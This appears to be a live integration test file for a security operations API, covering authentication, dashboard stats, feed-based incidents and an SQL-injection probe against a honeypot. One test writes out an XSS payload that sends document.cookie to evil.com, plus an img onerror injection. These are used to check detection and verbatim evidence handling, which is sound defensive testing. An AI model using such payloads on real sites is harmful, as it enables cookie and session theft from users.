"""Endpoints behind the War Room UI, over real HTTP with real Supabase JWTs and real telemetry (PRD 3.5)."""

from __future__ import annotations

import asyncio
import uuid
from collections.abc import AsyncIterator, Iterator

import httpx
import pytest
import pytest_asyncio
from ingestor.collectors.base import Event
from ingestor.collectors.nginx import run_nginx_collector
from ingestor.forwarder import Forwarder

from tests.live.server import running_api
from tests.live.supabase_users import TestUser
from tests.live.support import LiveEnv
from tests.live.test_pipeline_live import HONEYPOT, capture_honeypot_event, purge_ip

pytestmark = pytest.mark.live
FEED_TYPES = {"threatfox": "threatfox_live", "dshield": "dshield_live"}


@pytest.fixture(scope="module")
def api_url() -> Iterator[str]:
    with running_api(auto_investigate=False) as url:
        yield url


@pytest_asyncio.fixture
async def client(api_url: str) -> AsyncIterator[httpx.AsyncClient]:
    async with httpx.AsyncClient(base_url=api_url, timeout=90) as c:
        yield c


async def drop_incident(env: LiveEnv, incident_id: str) -> None:
    """Unlink feed rows (they are real threat intel and are kept), delete the rest, then the incident."""
    await env.pool.execute(
        "UPDATE security_logs SET incident_id = NULL WHERE incident_id = $1::uuid AND source_type LIKE '%\\_live'",
        incident_id)
    await env.pool.execute("DELETE FROM security_logs WHERE incident_id = $1::uuid", incident_id)
    await env.pool.execute("DELETE FROM incidents WHERE id = $1::uuid", incident_id)


# ------------------------------------------------------------------ identity and dashboard


async def test_me_and_dashboard_require_a_token_and_report_the_real_role(
    env: LiveEnv, client: httpx.AsyncClient, admin: TestUser, auditor: TestUser, responder: TestUser
) -> None:
    for path in ("/api/v1/me", "/api/v1/dashboard/stats"):
        assert (await client.get(path)).status_code == 401
        assert (await client.get(path, headers={"Authorization": "Bearer not.a.jwt"})).status_code == 401
    for user in (admin, auditor, responder):
        me = (await client.get("/api/v1/me", headers=user.headers)).json()
        assert me == {"user_id": str(user.soc.user_id), "email": user.soc.email, "role": user.soc.role}

    stats = (await client.get("/api/v1/dashboard/stats", headers=auditor.headers)).json()
    assert set(stats["open_by_severity"]) == {"CRITICAL", "HIGH", "MEDIUM", "LOW"}
    assert stats["total_incidents"] == await env.pool.fetchval("SELECT count(*) FROM incidents")
    assert stats["events_last_24h"] is not None
    fp = stats["false_positive"]
    assert fp["rate"] is None if fp["assessed"] == 0 else 0 <= fp["rate"] <= 1
    assert stats["mttd"]["incidents"] >= 0


# ------------------------------------------------------------------ evidence is returned as data


async def test_attacker_payload_is_returned_verbatim_for_the_ui_to_escape(
    env: LiveEnv, client: httpx.AsyncClient, api_url: str, auditor: TestUser
) -> None:
    """A real request carrying the PRD's XSS payload hits the real honeypot and flows through the real
    pipeline. The API must hand it back untouched as JSON data (escaping is the UI's job, tested there)."""
    marker = uuid.uuid4().hex
    script = "<script>fetch('https://evil.com?'+document.cookie)</script>"
    event = await capture_honeypot_event(marker, f"/search?q={script}&m={marker}", "Mozilla/5.0 <img src=x onerror=alert(1)>")
    ip = event["source_ip"]
    await purge_ip(env, ip)
    try:
        async with httpx.AsyncClient(timeout=60) as http:
            out = await Forwarder(http, api_url, env.settings.require("ingest_hmac_secret")).send([event])
        assert out["incidents_created"] == 1
        incident_id = await env.pool.fetchval("SELECT id FROM incidents WHERE primary_ioc = $1", ip)
        resp = await client.get(f"/api/v1/incidents/{incident_id}/logs", headers=auditor.headers)
        assert resp.status_code == 200
        assert resp.headers["content-type"].startswith("application/json")
        rows = resp.json()
        assert any(marker in (r["request_uri"] or "") for r in rows)
        assert any("<script>" in (r["request_uri"] or "") or "%3cscript" in (r["request_uri"] or "").lower() for r in rows)
        rules = {rule for r in rows for rule in (r["detection"] or {}).get("rules", [])}
        assert "web_xss" in rules, rules
    finally:
        await purge_ip(env, ip)


# ------------------------------------------------------------------ trigger bar


async def test_trigger_bar_is_closed_to_everyone_but_administrators(
    client: httpx.AsyncClient, auditor: TestUser, responder: TestUser
) -> None:
    for path, body in (("/api/v1/trigger/sqli-probe", None), ("/api/v1/trigger/feed-incident", {"source": "threatfox"})):
        assert (await client.post(path, json=body)).status_code == 401
        for user in (auditor, responder):
            assert (await client.post(path, json=body, headers=user.headers)).status_code == 403


async def test_feed_trigger_validates_its_input(client: httpx.AsyncClient, admin: TestUser) -> None:
    for bad in ({"source": "evil"}, {"source": "threatfox", "extra": 1}, {}):
        resp = await client.post("/api/v1/trigger/feed-incident", json=bad, headers=admin.headers)
        assert resp.status_code == 422, bad


@pytest.mark.parametrize("choice", ["threatfox", "dshield"])
async def test_feed_trigger_opens_an_incident_from_a_real_stored_record(
    env: LiveEnv, client: httpx.AsyncClient, admin: TestUser, choice: str
) -> None:
    source_type = FEED_TYPES[choice]
    if not await env.pool.fetchval(
            "SELECT count(*) FROM security_logs WHERE source_type = $1 AND incident_id IS NULL", source_type):
        pytest.skip(f"no unlinked live {source_type} rows stored (is the telemetry ingestor feeding the DB?)")
    created: list[str] = []
    try:
        first = await client.post("/api/v1/trigger/feed-incident", json={"source": choice}, headers=admin.headers)
        assert first.status_code == 200, first.text
        body = first.json()
        created.append(body["incident_id"])
        linked = await env.pool.fetchrow(
            "SELECT host(source_ip) AS ip, file_hash_sha256, raw_payload FROM security_logs "
            "WHERE incident_id = $1::uuid AND source_type = $2", body["incident_id"], source_type)
        assert linked is not None, "the incident must be backed by the stored real feed record"
        inc = await env.pool.fetchrow(
            "SELECT primary_ioc, ioc_type, severity::text AS severity, status::text AS status FROM incidents "
            "WHERE id = $1::uuid", body["incident_id"])
        assert inc is not None and inc["status"] == "OPEN"
        assert inc["primary_ioc"] == body["indicator"] and inc["ioc_type"] == body["indicator_type"]
        # the indicator is exactly what the real record carries
        assert inc["primary_ioc"] in {linked["ip"], linked["file_hash_sha256"], linked["raw_payload"].get("ioc"),
                                      linked["raw_payload"].get("host")}
        if choice == "dshield":
            assert inc["ioc_type"] == "ip" and inc["severity"] == "MEDIUM"

        # a second click promotes a different record: the first one is already linked
        second = await client.post("/api/v1/trigger/feed-incident", json={"source": choice}, headers=admin.headers)
        assert second.status_code == 200, second.text
        created.append(second.json()["incident_id"])
        assert second.json()["incident_id"] != body["incident_id"]
        assert second.json()["indicator"] != body["indicator"] or second.json()["indicator_type"] != "ip"
    finally:
        for incident_id in created:
            await drop_incident(env, incident_id)


async def test_sqli_probe_runs_a_real_attack_through_the_real_pipeline(
    env: LiveEnv, client: httpx.AsyncClient, api_url: str, admin: TestUser
) -> None:
    """The API sends a real SQL-injection request to the honeypot; the ingestor's real nginx collector
    reads the real log line and forwards it (signed) to the API, which opens the incident."""
    stop = asyncio.Event()
    forwarded: list[Event] = []
    http = httpx.AsyncClient(timeout=60)
    forwarder = Forwarder(http, api_url, env.settings.require("ingest_hmac_secret"))

    async def sink(event: Event) -> None:
        forwarded.append(event)
        await forwarder.send([event])

    collector = asyncio.create_task(run_nginx_collector(HONEYPOT, "soc-honeypot", 0, sink, stop))
    await asyncio.sleep(2.0)
    ip: str | None = None
    try:
        resp = await client.post("/api/v1/trigger/sqli-probe", headers=admin.headers)
        assert resp.status_code == 200, resp.text
        body = resp.json()
        ip = body["source_ip"]
        assert body["honeypot_status"] == 200
        assert body["incident_id"] is not None and body["severity"] in ("HIGH", "CRITICAL")
        assert any("sqli" in rule for rule in body["rules"]), body["rules"]
        assert any(body["marker"] in e.get("request_uri", "") for e in forwarded)
        assert await env.pool.fetchval("SELECT count(*) FROM incidents WHERE id = $1::uuid", body["incident_id"]) == 1
    finally:
        stop.set()
        await asyncio.wait_for(collector, 10)
        await http.aclose()
        if ip:
            await purge_ip(env, ip)
